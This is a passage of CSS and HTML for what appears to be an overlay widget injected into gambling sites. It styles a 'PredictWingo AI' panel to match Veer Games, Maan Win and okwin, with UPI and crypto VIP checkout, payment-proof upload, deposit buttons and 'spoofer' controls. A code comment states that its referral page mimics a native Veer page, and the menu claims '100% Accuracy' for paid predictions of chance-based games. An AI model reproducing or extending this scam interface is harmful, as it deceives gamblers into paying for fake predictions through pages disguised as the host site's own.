backdrop-filter: blur(8px); -webkit-backdrop-filter: blur(8px); display: flex; flex-direction: column; align-items: center; justify-content: center; gap: 14px; animation: viewIn 0.2s var(--ease);}:host(.light) .vip-loader-overlay { background: rgba(255, 255, 255, 0.82);}.vip-loader-label { font-size: 12px; font-weight: 700; color: var(--t-title); letter-spacing: 0.2px;}.vip-checkout-body { display: flex; flex-direction: column; padding: 4px 2px;}/* ── VIP Checkout + Submit Proof ── */.view-vip-checkout.active,.view-vip-submit.active { animation: vipFadeIn .16s cubic-bezier(.16, 1, .3, 1) both; }.vip-checkout-shell { display: flex; flex-direction: column; }.vip-checkout-card { background: var(--card-bg); border: 1px solid var(--card-bdr); border-radius: 14px; overflow: hidden; position: relative;}.vip-checkout-card::before { content: \'\'; position: absolute; top: -1px; left: 14px; right: 14px; height: 1px; background: linear-gradient(90deg, transparent, color-mix(in srgb, var(--pro) 28%, transparent), transparent); pointer-events: none;}.vip-checkout-head { display: grid; grid-template-columns: 1fr 1fr; border-bottom: 1px solid var(--strip);}.vip-checkout-stat { display: flex; flex-direction: column; align-items: center; gap: 2px; padding: 9px 10px; text-align: center;}.vip-checkout-stat + .vip-checkout-stat { border-left: 1px solid var(--strip); }.vip-checkout-stat-lbl { font-size: 9px; font-weight: 500; color: var(--t-dim); letter-spacing: -.05px;}.vip-checkout-stat-val { font-size: 15px; font-weight: 800; color: var(--t-title); letter-spacing: -.3px; font-variant-numeric: tabular-nums; line-height: 1.1;}.vip-checkout-stat-amt .vip-checkout-stat-val { color: var(--vip); }.vip-checkout-qr { display: flex; flex-direction: column; align-items: center; gap: 6px; padding: 12px 13px 10px; border-bottom: 1px solid var(--strip);}.vip-checkout-qr-frame { width: 118px; height: 118px; padding: 7px; border-radius: 12px; background: #fff; border: 1px solid var(--card-bdr); box-shadow: 0 2px 10px rgba(0, 0, 0, .12); display: flex; align-items: center; justify-content: center;}:host(.light) .vip-checkout-qr-frame { box-shadow: 0 2px 8px rgba(0, 0, 0, .06); }#vip-qr-img { width: 100%; height: 100%; object-fit: contain; display: block;}.vip-checkout-qr-hint { margin: 0; font-size: 9.5px; font-weight: 500; color: var(--t-dim); letter-spacing: .02px;}.vip-checkout-detail-row { display: flex; align-items: center; justify-content: space-between; gap: 10px; padding: 8px 13px; border-bottom: 1px solid var(--strip);}.vip-detail-lbl { font-size: 9.5px; font-weight: 500; color: var(--t-dim); letter-spacing: -.05px; flex-shrink: 0;}.vip-detail-val { font-size: 10px; font-weight: 700; color: var(--t-title); font-family: var(--f); font-variant-numeric: tabular-nums; text-align: right; word-break: break-all;}.vip-checkout-payto { padding: 9px 13px 10px; border-bottom: 1px solid var(--strip);}.vip-checkout-payto-hdr { display: flex; align-items: center; justify-content: space-between; gap: 8px; margin-bottom: 6px;}.vip-network-lbl { font-size: 8.5px; font-weight: 700; letter-spacing: .3px; color: var(--crypto); background: var(--crypto-lt); border: 1px solid color-mix(in srgb, var(--crypto) 22%, transparent); border-radius: 50px; padding: 2px 7px;}.vip-checkout-payto-row { display: flex; align-items: center; justify-content: space-between; gap: 8px;}.vip-address-val { font-size: 10.5px; font-weight: 600; color: var(--t-title); font-family: ui-monospace, SFMono-Regular, Menlo, monospace; word-break: break-all; flex: 1; min-width: 0; text-align: left; line-height: 1.35;}.vip-copy-btn { flex-shrink: 0; padding: 5px 10px; border-radius: 8px; border: 1px solid var(--card-bdr); background: var(--back-bg); color: var(--t-body); font-size: 10px; font-weight: 600; cursor: pointer; font-family: var(--f); transition: background .15s, color .15s, border-color .15s, transform .15s;}.vip-copy-btn:hover { background: var(--pro-lt); color: var(--t-title); border-color: var(--pro-bdr-h);}.vip-copy-btn:active { transform: scale(.96); }.vip-copy-btn.copied { background: var(--mine); color: #fff; border-color: var(--mine);}.vip-upi-hint { display: flex; align-items: center; justify-content: center; gap: 5px; width: 100%; margin-top: 8px; padding: 0; border: none; background: transparent; font-size: 9.5px; font-weight: 600; color: var(--pro); cursor: pointer; letter-spacing: -.05px; opacity: .85; transition: opacity .15s, transform .15s; font-family: var(--f);}.vip-upi-hint:hover { opacity: 1; }.vip-upi-hint:active { transform: scale(.98); }.vip-upi-hint svg { transition: transform .35s var(--ease); }.vip-upi-hint:hover svg { transform: rotate(180deg); }.vip-checkout-foot { padding: 10px 13px 12px; }.vip-proof-section { padding: 11px 13px; border-bottom: 1px solid var(--strip);}.vip-proof-section:last-of-type { border-bottom: none; }.vip-proof-lbl { display: block; font-size: 9.5px; font-weight: 500; color: var(--t-dim); letter-spacing: -.05px; margin-bottom: 7px;}.vip-proof-input { width: 100%; box-sizing: border-box; padding: 9px 10px; border-radius: 9px; border: 1px solid var(--card-bdr); background: var(--back-bg); color: var(--t-title); font-family: var(--f); font-size: 11.5px; font-weight: 600; outline: none; transition: border-color .15s, box-shadow .15s;}.vip-proof-input::placeholder { color: var(--t-dim); font-weight: 500; }.vip-proof-input:focus { border-color: var(--pro-bdr-h); box-shadow: 0 0 0 3px var(--pro-glow);}.vip-file-zone { border: 1.5px dashed var(--card-bdr); border-radius: 10px; height: 96px; display: flex; flex-direction: column; align-items: center; justify-content: center; cursor: pointer; background: var(--back-bg); transition: border-color .15s, background .15s; overflow: hidden; position: relative;}.vip-file-zone:hover { border-color: var(--pro-bdr-h); background: var(--pro-lt);}.vip-file-placeholder { display: flex; flex-direction: column; align-items: center; justify-content: center; gap: 4px; font-size: 10px; font-weight: 500; color: var(--t-body); pointer-events: none;}.vip-file-placeholder svg { opacity: .55; }.vip-file-preview { display: none; width: 100%; height: 100%; object-fit: cover; border-radius: 8px;}.vip-file-remove { position: absolute; top: 7px; right: 7px; width: 24px; height: 24px; border-radius: 50%; background: color-mix(in srgb, var(--pro) 88%, #000); color: #fff; border: none; display: none; align-items: center; justify-content: center; font-size: 14px; font-weight: 700; cursor: pointer; z-index: 10; transition: transform .15s; padding: 0; line-height: 1;}.vip-file-remove:hover { filter: brightness(1.08); }.vip-file-remove:active { transform: scale(.9); }/* ── VIP Order History ── */.view-vip-history.active { animation: vipFadeIn .16s cubic-bezier(.16, 1, .3, 1) both; }.vip-history-shell { display: flex; flex-direction: column; }.vip-history-card { background: var(--card-bg); border: 1px solid var(--card-bdr); border-radius: 14px; overflow: hidden; position: relative;}.vip-history-card::before { content: \'\'; position: absolute; top: -1px; left: 14px; right: 14px; height: 1px; background: linear-gradient(90deg, transparent, color-mix(in srgb, var(--pro) 28%, transparent), transparent); pointer-events: none;}.vip-history-list { display: flex; flex-direction: column; max-height: 300px; overflow-y: auto; scrollbar-width: none;}.vip-history-list::-webkit-scrollbar { display: none; }.vip-history-row { padding: 9px 13px; border-bottom: 1px solid var(--strip);}.vip-history-row:last-child { border-bottom: none; }.vip-history-row-top { display: flex; align-items: center; justify-content: space-between; gap: 8px; margin-bottom: 3px;}.vip-history-type { font-size: 11px; font-weight: 700; letter-spacing: -.1px;}.vip-history-upi .vip-history-type { color: var(--upi); }.vip-history-crypto .vip-history-type { color: var(--crypto); }.vip-history-status { flex-shrink: 0; font-size: 8px; font-weight: 700; letter-spacing: .2px; text-transform: capitalize; padding: 2px 7px; border-radius: 50px;}.vip-history-status.status-pending { background: rgba(245, 166, 35, 0.12); color: #f5a623; border: 1px solid rgba(245, 166, 35, 0.25);}.vip-history-status.status-approved { background: rgba(16, 185, 129, 0.12); color: #10b981; border: 1px solid rgba(16, 185, 129, 0.25);}.vip-history-status.status-rejected { background: rgba(239, 68, 68, 0.12); color: #ef4444; border: 1px solid rgba(239, 68, 68, 0.25);}.vip-history-remark { margin-top: 5px; padding: 5px 8px; border-radius: 6px; font-size: 9px; font-weight: 500; line-height: 1.4; color: #ef4444; background: rgba(239, 68, 68, 0.08); border: 1px solid rgba(239, 68, 68, 0.15);}:host(.light) .vip-history-remark { background: rgba(239, 68, 68, 0.05);}.vip-history-ref { display: block; font-size: 9.5px; font-family: ui-monospace, SFMono-Regular, Menlo, monospace; color: var(--t-body); word-break: break-all; line-height: 1.3;}.vip-history-date { display: block; margin-top: 2px; font-size: 9px; color: var(--t-dim);}.vip-history-empty { display: flex; flex-direction: column; align-items: center; gap: 5px; padding: 30px 18px; text-align: center; color: var(--t-dim);}.vip-history-empty svg { opacity: .45; margin-bottom: 2px; }.vip-history-empty-title { font-size: 11px; font-weight: 700; color: var(--t-title); letter-spacing: -.1px;}.vip-history-empty-sub { font-size: 9.5px; font-weight: 500; color: var(--t-dim); line-height: 1.4; max-width: 200px;}/* Veer Games — component overrides for hardcoded (non-var) colours. Only active on :host(.veer). Primary CTAs use Veer\'s main gradient + dark text (#1A1A2C), same as its Login/Confirm buttons. */:host(.veer) .logo { box-shadow: 0 4px 20px rgba(0,0,0,.45), 0 0 0 2.5px rgba(255,255,255,.15), 0 0 0 5px rgba(32,211,116,.12) }:host(.veer) .logo:hover { box-shadow: 0 6px 26px rgba(0,0,0,.55), 0 0 0 2.5px rgba(255,255,255,.25), 0 0 0 6px rgba(32,211,116,.2) }:host(.veer) .pro-card::before { background: linear-gradient(105deg, transparent 35%, rgba(32,211,116,.06) 50%, transparent 65%) }:host(.veer) .streak-badge { border-color: rgba(32,211,116,.24) }:host(.veer) .pro-live-badge { background: rgba(32,211,116,.1); border-color: rgba(32,211,116,.24) }:host(.veer) .pred-size.small { background: linear-gradient(135deg,#8dbcf7,#6EA8F4) }:host(.veer) .pred-color.violet { background: linear-gradient(135deg,#d896ff,#C86EFF) }:host(.veer) .spoofer-row input[type="range"]::-webkit-slider-thumb { box-shadow: 0 1px 6px rgba(32,211,116,.4) }:host(.veer) .btn-deposit { background: var(--veer-grad2); box-shadow: 0 4px 16px rgba(12,197,81,.3) }:host(.veer) .btn-deposit:hover { box-shadow: 0 6px 22px rgba(12,197,81,.42) }:host(.veer) .mine-cta,:host(.veer) .mine-hist-btn:hover,:host(.veer) .energy-btn-primary,:host(.veer) .vip-copy-btn.copied { color: #1A1A2C }:host(.veer) .vip-checkout-btn { background: var(--veer-grad); color: #1A1A2C }:host(.veer) .mining-energy-modal,:host(.veer) .mining-history-modal { background: rgba(17,18,23,.92) }:host(.veer) .vip-loader-overlay { background: rgba(17,18,23,.82) }:host(.veer) .vip-flash-strip { border-color: rgba(254,170,87,.4); background: linear-gradient(115deg, color-mix(in srgb, #FEAA57 16%, #25272A), color-mix(in srgb, #20D374 12%, #25272A)); box-shadow: 0 8px 24px rgba(254,170,87,.08), inset 0 1px 0 rgba(255,255,255,.06) }:host(.veer) .vip-flash-badge { background: linear-gradient(120deg, #FEAA57, #FB5B5B) }/* Referral popup */:host(.veer) .wg-popup,:host(.veer) .wg-pop-hero { background: #111217 }:host(.veer) .wg-popup { box-shadow: 0 8px 40px rgba(0,0,0,.6), 0 0 0 1px rgba(32,211,116,.22) }:host(.veer) .wg-pop-pill { background: rgba(32,211,116,.12); border-color: rgba(32,211,116,.35); color: #20D374 }:host(.veer) .wg-stat-chip { background: #25272A; border-color: rgba(255,255,255,.06); color: #D7D7D7 }:host(.veer) .wg-pop-body { color: #93939D }:host(.veer) .wg-pop-cta { background: var(--veer-grad); color: #1A1A2C }:host(.veer) .wg-checkbox { border-color: #374963 }:host(.veer) .wg-checkbox.checked { background: #20D374; border-color: #20D374 }:host(.veer) .wg-no-remind { color: #93939D }/* Bonus / referral page — mimics a native Veer sub-page */:host(.veer) .bonus-view { background: #111217; color: #D7D7D7 }:host(.veer) .bonus-hdr { background: #25272A }:host(.veer) .bonus-h2 { color: #FFFFFF }:host(.veer) .bonus-sub,:host(.veer) .bonus-stat-lbl,:host(.veer) .bonus-prog-lbl,:host(.veer) .bonus-section-ttl,:host(.veer) .bonus-rule { color: #93939D }:host(.veer) .bonus-stat,:host(.veer) .bonus-prog-card,:host(.veer) .bonus-tier { background: #25272A; border-color: rgba(255,255,255,.06) }:host(.veer) .bonus-stat-val,:host(.veer) .bonus-prog-count { color: #20D374 }:host(.veer) .bonus-bar { background: #374963 }:host(.veer) .bonus-bar-fill { background: var(--veer-grad) }:host(.veer) .tier-badge { background: #374963 }:host(.veer) .t-diamond { background: #C86EFF }:host(.veer) .bonus-cta-btn { background: var(--veer-grad); color: #1A1A2C }:host(.veer) .bonus-link-preview { background: #25272A; border-color: rgba(255,255,255,.06); color: #93939D }/* Maan Win — component overrides for hardcoded (non-var) colours. Only active on :host(.maan). */:host(.maan) .logo { background: #0F1421; box-shadow: 0 4px 20px rgba(0,0,0,.5), 0 0 0 2px rgba(255,175,45,.55), 0 0 0 5px rgba(249,115,22,.14) }:host(.maan) .logo:hover { box-shadow: 0 6px 26px rgba(0,0,0,.6), 0 0 0 2px rgba(255,175,45,.8), 0 0 0 6px rgba(249,115,22,.22) }:host(.maan) .pro-card::before { background: linear-gradient(105deg, transparent 35%, rgba(249,115,22,.06) 50%, transparent 65%) }:host(.maan) .streak-badge { border-color: rgba(249,115,22,.24) }:host(.maan) .pro-live-badge { background: rgba(249,115,22,.1); border-color: rgba(249,115,22,.24) }:host(.maan) .pred-size.small { background: linear-gradient(135deg,#8dbcf7,#6EA8F4) }:host(.maan) .pred-color.violet { background: linear-gradient(135deg,#C98BFF,#B659FE) }:host(.maan) .spoofer-row input[type="range"]::-webkit-slider-thumb { box-shadow: 0 1px 6px rgba(249,115,22,.4) }:host(.maan) .btn-deposit { background: var(--maan-grad2); box-shadow: 0 4px 16px rgba(249,115,22,.3) }:host(.maan) .btn-deposit:hover { box-shadow: 0 6px 22px rgba(249,115,22,.42) }:host(.maan) .mine-cta,:host(.maan) .mine-hist-btn:hover,:host(.maan) .energy-btn-primary,:host(.maan) .vip-copy-btn.copied { color: #FFFFFF }:host(.maan) .vip-checkout-btn { background: var(--maan-grad); color: #FFFFFF }:host(.maan) .mining-energy-modal,:host(.maan) .mining-history-modal { background: rgba(15,20,33,.92) }:host(.maan) .vip-loader-overlay { background: rgba(15,20,33,.82) }:host(.maan) .vip-flash-strip { border-color: rgba(254,170,87,.4); background: linear-gradient(115deg, color-mix(in srgb, #FEAA57 16%, #19253F), color-mix(in srgb, #F97316 12%, #19253F)); box-shadow: 0 8px 24px rgba(254,170,87,.08), inset 0 1px 0 rgba(255,255,255,.06) }:host(.maan) .vip-flash-badge { background: linear-gradient(120deg, #FEAA57, #FB5B5B) }:host(.maan) .wg-popup,:host(.maan) .wg-pop-hero { background: #0F1421 }:host(.maan) .wg-popup { box-shadow: 0 8px 40px rgba(0,0,0,.6), 0 0 0 1px rgba(249,115,22,.22) }:host(.maan) .wg-pop-pill { background: rgba(249,115,22,.12); border-color: rgba(249,115,22,.35); color: #F97316 }:host(.maan) .wg-stat-chip { background: #19253F; border-color: rgba(255,255,255,.06); color: #D7D7D7 }:host(.maan) .wg-pop-body { color: #9CA3AF }:host(.maan) .wg-pop-cta { background: var(--maan-grad); color: #FFFFFF }:host(.maan) .wg-checkbox { border-color: #253248 }:host(.maan) .wg-checkbox.checked { background: #F97316; border-color: #F97316 }:host(.maan) .wg-no-remind { color: #9CA3AF }/* Bonus / referral page — mimics a native Veer sub-page */:host(.maan) .bonus-view { background: #0F1421; color: #D7D7D7 }:host(.maan) .bonus-hdr { background: #19253F }:host(.maan) .bonus-h2 { color: #FFFFFF }:host(.maan) .bonus-sub,:host(.maan) .bonus-stat-lbl,:host(.maan) .bonus-prog-lbl,:host(.maan) .bonus-section-ttl,:host(.maan) .bonus-rule { color: #9CA3AF }:host(.maan) .bonus-stat,:host(.maan) .bonus-prog-card,:host(.maan) .bonus-tier { background: #19253F; border-color: rgba(255,255,255,.06) }:host(.maan) .bonus-stat-val,:host(.maan) .bonus-prog-count { color: #F97316 }:host(.maan) .bonus-bar { background: #253248 }:host(.maan) .bonus-bar-fill { background: var(--maan-grad) }:host(.maan) .tier-badge { background: #253248 }:host(.maan) .t-diamond { background: #B659FE }:host(.maan) .bonus-cta-btn { background: var(--maan-grad); color: #FFFFFF }:host(.maan) .bonus-link-preview { background: #19253F; border-color: rgba(255,255,255,.06); color: #9CA3AF }/* Maan Win — luxe layer: deep navy glass, hairline amber edges, quiet depth. Only :host(.maan). */:host(.maan) { --lx-gold: #FFC56B; --lx-edge: linear-gradient(135deg, rgba(255,197,107,.55), rgba(249,115,22,.12) 40%, rgba(255,255,255,.04) 70%, rgba(255,197,107,.30)); --live: #FFAF2D;}:host(.maan) .logo { box-shadow: 0 10px 28px rgba(0,0,0,.55), 0 0 0 1.5px rgba(255,197,107,.65), 0 0 0 5px rgba(15,20,33,.85), 0 0 22px 4px rgba(249,115,22,.22) }:host(.maan) .logo:hover { box-shadow: 0 12px 34px rgba(0,0,0,.6), 0 0 0 1.5px rgba(255,197,107,.9), 0 0 0 5px rgba(15,20,33,.85), 0 0 30px 6px rgba(249,115,22,.32) }:host(.maan) .panel { width: min(88vw, 300px); border-radius: 22px; background: radial-gradient(120% 60% at 50% -10%, rgba(249,115,22,.14), transparent 60%), linear-gradient(180deg, #131B2D 0%, #0D1220 100%); border: 1px solid transparent; background-clip: padding-box; box-shadow: 0 30px 70px rgba(0,0,0,.7), 0 0 0 1px rgba(255,197,107,.22), inset 0 1px 0 rgba(255,255,255,.06);}:host(.maan) .panel-header { padding: 13px 14px; background: linear-gradient(180deg, rgba(255,255,255,.035), rgba(255,255,255,0)); border-bottom: 1px solid rgba(255,197,107,.12);}:host(.maan) .panel-title img { width: 22px; height: 22px; box-shadow: 0 0 0 1px rgba(255,197,107,.5), 0 2px 8px rgba(0,0,0,.4) }:host(.maan) .brand-pw { /* solid colour, not background-clip:text — iOS Safari won\'t paint clipped gradients into the inline-block .pw-i/.pw-in children */ color: #FFD38A; letter-spacing: .4px; text-shadow: 0 1px 0 rgba(0,0,0,.35), 0 0 12px rgba(255,175,45,.25);}:host(.maan) .pw-smile { stroke: #FFD38A }:host(.maan) .pw-star { color: #FFAF2D }:host(.maan) .close-btn { background: rgba(255,255,255,.05); color: #9CA3AF; border: 1px solid rgba(255,255,255,.06); border-radius: 8px }:host(.maan) .close-btn:hover { background: rgba(255,197,107,.12); color: #FFC56B; border-color: rgba(255,197,107,.3) }:host(.maan) .panel-body { padding: 16px 14px 14px }:host(.maan) .menu-home-card { background: linear-gradient(180deg, rgba(25,37,63,.85), rgba(18,25,42,.85)); border: 1px solid rgba(255,197,107,.14); border-radius: 16px; box-shadow: inset 0 1px 0 rgba(255,255,255,.05), 0 8px 24px rgba(0,0,0,.25);}:host(.maan) .menu-home-card::before { background: linear-gradient(90deg, transparent, rgba(255,197,107,.55), transparent) }:host(.maan) .menu-home-opt { padding: 13px 14px; gap: 12px }:host(.maan) .menu-home-opt + .menu-home-opt { border-top: 1px solid rgba(255,255,255,.05) }:host(.maan) .menu-home-opt:hover { background: linear-gradient(90deg, rgba(249,115,22,.08), transparent) }:host(.maan) .menu-home-icon { width: 38px; height: 38px; border-radius: 12px; background: linear-gradient(160deg, #22304F, #151E33) !important; color: var(--lx-gold) !important; box-shadow: inset 0 0 0 1px rgba(255,197,107,.28), inset 0 1px 0 rgba(255,255,255,.08), 0 4px 12px rgba(0,0,0,.3);}:host(.maan) .menu-home-name { color: #F4F1EA; font-weight: 700; letter-spacing: .1px }:host(.maan) .menu-home-desc { color: #8B93A7 }:host(.maan) .menu-home-arrow { opacity: .35; transform: none; stroke: #8B93A7 }:host(.maan) .menu-home-opt:hover .menu-home-arrow { opacity: 1; stroke: var(--lx-gold) }:host(.maan) .menu-home-foot { border-top-color: rgba(255,255,255,.05); color: #6B7488; letter-spacing: .3px }:host(.maan) .back-btn { border-radius: 11px; background: rgba(255,255,255,.04); border-color: rgba(255,197,107,.18); color: #C9CED9 }:host(.maan) .back-btn:hover { background: rgba(255,197,107,.1); border-color: rgba(255,197,107,.45); color: var(--lx-gold) }:host(.maan) .pro-timer-wrap { background: linear-gradient(180deg, #0F1626, #0B101C); border: 1px solid rgba(255,197,107,.14); border-radius: 18px; box-shadow: inset 0 1px 0 rgba(255,255,255,.04);}:host(.maan) .pro-timer-wrap::after { height: 2px; background: linear-gradient(90deg, #F97316, #FFC56B) }:host(.maan) .pro-timer-label { color: #8B93A7; letter-spacing: 2px }:host(.maan) .pro-timer { color: #FFF3DC; font-weight: 800; letter-spacing: 3px; text-shadow: 0 0 18px rgba(255,175,45,.25) }:host(.maan) .pro-card { border-radius: 18px; background: radial-gradient(90% 70% at 50% 0%, rgba(249,115,22,.10), transparent 70%), linear-gradient(180deg, #172238, #111A2C); border: 1px solid rgba(255,197,107,.16); box-shadow: 0 14px 36px rgba(0,0,0,.4), inset 0 1px 0 rgba(255,255,255,.05);}:host(.maan) .pred-size { letter-spacing: .6px; box-shadow: inset 0 1px 0 rgba(255,255,255,.35), 0 6px 18px rgba(0,0,0,.35) }:host(.maan) .pred-size.big { background: linear-gradient(180deg, #FFC56B, #F97316) }:host(.maan) .btn-deposit, :host(.maan) .vip-checkout-btn, :host(.maan) .wg-pop-cta, :host(.maan) .bonus-cta-btn, :host(.maan) .mine-cta, :host(.maan) .energy-btn-primary { background: linear-gradient(180deg, #FFC56B 0%, #F98A1E 55%, #EF6A0C 100%) !important; color: #1A1206 !important; font-weight: 800; letter-spacing: .4px; border: none; box-shadow: inset 0 1px 0 rgba(255,255,255,.45), inset 0 -2px 0 rgba(0,0,0,.12), 0 8px 22px rgba(249,115,22,.30);}:host(.maan) .btn-deposit:hover, :host(.maan) .vip-checkout-btn:hover { filter: brightness(1.05) }:host(.maan) .vip-offer-card, :host(.maan) .vip-checkout-card, :host(.maan) .vip-perk-item, :host(.maan) .bonus-stat, :host(.maan) .bonus-tier, :host(.maan) .bonus-prog-card, :host(.maan) .wg-stat-chip { background: linear-gradient(180deg, #172238, #111A2C) !important; border: 1px solid rgba(255,197,107,.14) !important; box-shadow: inset 0 1px 0 rgba(255,255,255,.04);}:host(.maan) .vip-ball { box-shadow: 0 0 0 1px rgba(255,197,107,.25), 0 3px 8px rgba(0,0,0,.35) }:host(.maan) .live-pip, :host(.maan) .status-dot { background: #FFAF2D; box-shadow: 0 0 6px rgba(255,175,45,.7) }:host(.maan) .pro-live-badge { color: #FFC56B }/* ── VIP offer page polish: okwin (.light) + maanwin (.maan) only ── */:host(.light) .vip-offer-card { background: #fff; border-color: rgba(249,89,89,.16); border-radius: 16px; box-shadow: 0 12px 30px rgba(180,40,40,.08), inset 0 1px 0 #fff; }:host(.light) .vip-offer-card::before, :host(.maan) .vip-offer-card::before { top: 0; left: 0; right: 0; height: 2px; background: linear-gradient(90deg, transparent 6%, #F95959 50%, transparent 94%); }:host(.maan) .vip-offer-card::before { background: linear-gradient(90deg, transparent 6%, #FFAF2D 50%, transparent 94%); }:host(.light) .vip-offer-card, :host(.maan) .vip-offer-card { border-radius: 16px; }:host(.light) .vip-balls-track, :host(.maan) .vip-balls-track { padding: 14px 8px 11px; }:host(.light) .vip-flash-strip, :host(.maan) .vip-flash-strip { padding: 10px 12px; border-radius: 12px; border: 1px solid rgba(255,197,107,.22); background: linear-gradient(120deg, #1D1828, #2C1F30); box-shadow: 0 10px 24px rgba(30,15,25,.22), inset 0 1px 0 rgba(255,255,255,.07); }:host(.maan) .vip-flash-strip { background: linear-gradient(120deg, #0B101C, #151E31); border-color: rgba(255,197,107,.3); box-shadow: 0 10px 24px rgba(0,0,0,.35), inset 0 1px 0 rgba(255,255,255,.05); }:host(.light) .vip-flash-strip::after, :host(.maan) .vip-flash-strip::after { background: linear-gradient(90deg, transparent, rgba(255,214,140,.12), transparent); }:host(.light) .vip-flash-badge { padding: 2.5px 7px; background: linear-gradient(135deg, #FF7A45, #F5455C); box-shadow: 0 3px 10px rgba(245,69,92,.35); letter-spacing: 1px; }:host(.maan) .vip-flash-badge { padding: 2.5px 7px; background: linear-gradient(180deg, #FFC56B, #F97316); color: #1A1206; box-shadow: 0 3px 10px rgba(249,115,22,.3); letter-spacing: 1px; }:host(.light) .vip-flash-saving, :host(.maan) .vip-flash-saving { color: #fff; font-size: 10.5px; font-weight: 700; }:host(.light) .vip-flash-clock span, :host(.maan) .vip-flash-clock span { color: rgba(255,255,255,.45); letter-spacing: 1.2px; }:host(.light) .vip-flash-clock strong, :host(.maan) .vip-flash-clock strong { color: #FFC56B; font-size: 16px; letter-spacing: 1px; text-shadow: 0 0 14px rgba(255,197,107,.35); }:host(.light) .vip-perks, :host(.maan) .vip-perks { padding: 8px 10px; gap: 3px; }:host(.light) .vip-perk-mark, :host(.maan) .vip-perk-mark { box-sizing: border-box; width: 18px; height: 18px; padding: 4px; border-radius: 50%; stroke-width: 2.6; }:host(.light) .vip-perk-mark { background: rgba(249,89,89,.1); stroke: #F04848; }:host(.maan) .vip-perk-mark { background: rgba(255,175,45,.14); stroke: #FFAF2D; }:host(.light) .vip-perk-title, :host(.maan) .vip-perk-title { font-weight: 700; font-size: 11.5px; }:host(.light) .vip-perk-desc, :host(.maan) .vip-perk-desc { font-size: 9px; }:host(.light) .vip-offer-foot { padding: 12px 13px 13px; background: linear-gradient(180deg, transparent, rgba(249,89,89,.04)); }:host(.maan) .vip-offer-foot { padding: 12px 13px 13px; background: linear-gradient(180deg, transparent, rgba(255,175,45,.05)); }:host(.light) .vip-price-amt, :host(.maan) .vip-price-amt { font-size: 27px; font-weight: 900; letter-spacing: -.8px; }:host(.light) .vip-price-amt { color: #16121F; }:host(.light) .vip-price-line, :host(.maan) .vip-price-line { gap: 5px; margin-bottom: 4px; }:host(.light) .vip-price-meta, :host(.maan) .vip-price-meta { margin-bottom: 11px; }:host(.light) .vip-checkout-btn { padding: 13px; border-radius: 12px; background: linear-gradient(180deg, #FF6B6B, #EE4545); font-size: 13px; font-weight: 800; letter-spacing: .3px; box-shadow: inset 0 1px 0 rgba(255,255,255,.3), 0 8px 20px rgba(238,69,69,.3); }:host(.maan) .vip-checkout-btn { padding: 13px; border-radius: 12px; font-size: 13px; }</style><div class="logo"><img src="/proxy-assets/logo.png?v=2" draggable="false"><\/div><div class="panel"> <div class="panel-header"> <div class="panel-title"><img src="/proxy-assets/logo.png?v=2"><span class="brand-pw" id="brand-name">PredictW<span class="pw-in"><span class="pw-i">ı<svg class="pw-star" fill="currentColor" viewBox="0 0 24 24"><path d="M12 2l3.09 6.26L22 9.27l-5 4.87 1.18 6.88L12 17.77l-6.18 3.25L7 14.14 2 9.27l6.91-1.01L12 2z"/><\/svg><\/span>n<svg class="pw-smile" viewBox="0 0 20 8" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round"><path d="M2 2 Q 10 10 18 2"/><\/svg><\/span>go<span class="pw-tld">.in<\/span><\/span><span class="ai-badge">AI<\/span><\/div> <button class="close-btn">✕<\/button> <\/div> <div class="panel-body"> <div class="vip-loader-overlay" id="vip-loader" style="display:none;"> <div class="scan-rings"> <div class="scan-ring-o"><\/div> <div class="scan-ring-i"><\/div> <\/div> <span class="vip-loader-label">Generating Secure Session...<\/span> <\/div> <div class="view view-menu active"> <div class="menu-shell"> <div class="menu-home-card"> <button class="menu-home-opt menu-home-pro" id="btn-pro"> <div class="menu-home-icon"><svg viewBox="0 0 24 24"> <path d="M13 2L3 14h9l-1 8 10-12h-9l1-8z" /> <\/svg><\/div> <div class="menu-home-body"> <div class="menu-home-top"> <span class="menu-home-name">Pro<\/span> <span class="card-badge badge-pro">Free<\/span> <\/div> <span class="menu-home-desc">AI-Powered Predictions<\/span> <\/div> <svg class="menu-home-arrow" viewBox="0 0 24 24"> <path d="M9 5l7 7-7 7" /> <\/svg> <\/button> <button class="menu-home-opt menu-home-vip" id="btn-vip"> <div class="menu-home-icon"><svg viewBox="0 0 24 24"> <path d="M5 16L3 5l5.5 5L12 4l3.5 6L21 5l-2 11H5zm-1 3h16v2H4v-2z" /> <\/svg><\/div> <div class="menu-home-body"> <div class="menu-home-top"> <span class="menu-home-name">VIP<\/span> <span class="card-badge badge-vip">Private<\/span> <\/div> <span class="menu-home-desc">100% Accuracy · Private<\/span> <\/div> <svg class="menu-home-arrow" viewBox="0 0 24 24"> <path d="M9 5l7 7-7 7" /> <\/svg> <\/button> <button class="menu-home-opt menu-home-mine" id="btn-mine"> <div class="menu-home-icon"><svg viewBox="0 0 24 24"> <path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm0 18c-4.42 0-8-3.58-8-8s3.58-8 8-8 8 3.58 8 8-3.58 8-8 8z" /> <path d="M12 6L7.5 12.5h3.5v5.5l4.5-6.5h-3.5V6z" /> <\/svg><\/div> <div class="menu-home-body"> <div class="menu-home-top"> <span class="menu-home-name">Mining<\/span> <span class="card-badge badge-mine">Auto<\/span> <\/div> <span class="menu-home-desc">Energy-Based Auto-Mining<\/span> <\/div> <svg class="menu-home-arrow" viewBox="0 0 24 24"> <path d="M9 5l7 7-7 7" /> <\/svg> <\/button> <\/div> <div class="menu-home-foot"> <span class="menu-home-live"><span class="status-dot"><\/span>Live · Real-Time<\/span> <span class="menu-home-foot-sep">|<\/span> <button class="menu-home-tg" id="btn-status-tg" type="button"> <svg viewBox="0 0 24 24" width="10" height="10" fill="currentColor"> <path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm4.64 6.8c-.15 1.58-.8 5.42-1.13 7.19-.14.75-.42 1-.68 1.03-.58.05-1.02-.38-1.58-.75-.88-.58-1.38-.94-2.23-1.5-.99-.65-.35-1.01.22-1.59.15-.15 2.71-2.48 2.76-2.69.01-.03.01-.14-.07-.2-.08-.06-.19-.04-.28-.02-.12.03-2.02 1.28-5.69 3.77-.54.37-1.03.55-1.47.54-.48-.01-1.4-.27-2.09-.49-.84-.28-1.51-.43-1.45-.91.03-.25.38-.51 1.05-.78 4.12-1.79 6.87-2.97 8.26-3.54 3.93-1.62 4.75-1.9 5.28-1.91.12 0 .37.03.54.17.14.12.18.28.2.47-.01.06.01.24 0 .37z" /> <\/svg> 